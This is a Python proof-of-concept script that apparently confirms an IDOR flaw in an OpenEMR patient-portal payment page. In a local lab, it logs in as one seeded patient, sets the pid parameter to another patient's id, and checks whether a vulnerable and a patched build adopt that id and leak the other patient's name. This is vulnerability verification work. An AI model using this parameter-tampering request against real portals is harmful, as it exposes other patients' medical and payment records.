#!/usr/bin/env python3
"""CVE-2026-25147 portal cross-patient IDOR in portal/portal_payment.php.

In a patient-portal session, pid is pinned to $_SESSION['pid']. On vuln 7.0.4.0 the page then
UNCONDITIONALLY overrides it from the request:
    $pid = $_REQUEST['pid'] ?? $pid;
    $pid = ($_REQUEST['hidden_patient_code'] ?? null) > 0 ? $_REQUEST['hidden_patient_code'] : $pid;
so a logged-in portal patient A can set ?pid=B and the payment page operates on patient B
(cross-patient access). The 8.0.0.x fix wraps both lines in `if (!$isPortal) { ... }`, so in a
portal session the override is ignored and pid stays the session patient.

Confirm (read-only; snapshot/restore of the two seeded tables): portal-login as A, request
portal_payment.php?pid=B, and read the effective pid the page adopts (hidden_patient_code) plus
whether B's distinctive name leaks. Vuln -> pid becomes B; patched -> stays A.
"""
import os, re, sys
sys.path.insert(0, "/home/rezwan/openemr-lab/src")
import db_snapshot as snap, stage0_portal as sp

PW = os.environ.get("AMENDER_PASSWORD", "pass")
A_PID, B_PID = 900101, 900102
B_LNAME = "VICTIM25147B"
TABLES = ["patient_data", "patient_access_onsite"]
TARGETS = {8081: "VULN 7.0.4.0", 8085: "PATCHED 8.0.0.0"}

def run(port):
    base = f"http://localhost:{port}"
    sp.provision_patient(port, A_PID, "amndrA25147", PW, "a25147@example.com", fname="AttackerA", lname="AMNDR25147A")
    sp.provision_patient(port, B_PID, "amndrB25147", PW, "b25147@example.com", fname="Victim", lname=B_LNAME)
    s = sp.portal_login(base, "amndrA25147", PW, "a25147@example.com")
    if not s:
        return {"login": False}
    # baseline: no pid override -> should be A
    r0 = s.get(f"{base}/portal/portal_payment.php", params={"site": "default"}, timeout=40, verify=False)
    # attack: override pid to B
    r1 = s.get(f"{base}/portal/portal_payment.php", params={"site": "default", "pid": str(B_PID)}, timeout=40, verify=False)
    def effective_pid(html):
        m = re.search(r"hidden_patient_code[^>]*value=['\"]?(\d+)", html)
        return int(m.group(1)) if m else None
    base_pid = effective_pid(r0.text)
    attack_pid = effective_pid(r1.text)
    b_name_leaked = B_LNAME in r1.text
    return {"login": True, "baseline_pid": base_pid, "attack_pid": attack_pid,
            "overrode_to_B": attack_pid == B_PID, "b_name_leaked": b_name_leaked,
            "http": (r0.status_code, r1.status_code)}

if __name__ == "__main__":
    results = {}
    for port in (8081, 8085):
        print(f"\n===== [{TARGETS[port]} :{port}] =====")
        snap.snapshot(port, TABLES)
        try:
            r = run(port); results[port] = r
            if not r.get("login"):
                print("  portal login FAILED"); continue
            print(f"  http(base/attack)={r['http']}")
            print(f"  baseline effective pid (no override): {r['baseline_pid']} (should be A={A_PID})")
            print(f"  effective pid with ?pid={B_PID}: {r['attack_pid']}")
            print(f"  overrode portal session to victim B: {r['overrode_to_B']}")
            print(f"  victim B lname '{B_LNAME}' present in response: {r['b_name_leaked']}")
        except Exception as e:
            import traceback; traceback.print_exc()
        finally:
            snap.restore(port, TABLES)
            print(f"  restored; residual A rows={snap.row_count(port,'patient_data',f'pid={A_PID}')}")
    print("\n===== DIFFERENTIAL =====")
    v = results.get(8081, {}); p = results.get(8085, {})
    print(f"  VULN 8081 overrode portal pid to victim: {v.get('overrode_to_B')}")
    print(f"  PATCHED 8085 overrode portal pid to victim: {p.get('overrode_to_B')}")
    if v.get("overrode_to_B") and not p.get("overrode_to_B"):
        print("  => CONFIRMED: portal cross-patient IDOR on vuln, blocked by if(!isPortal) on patched.")
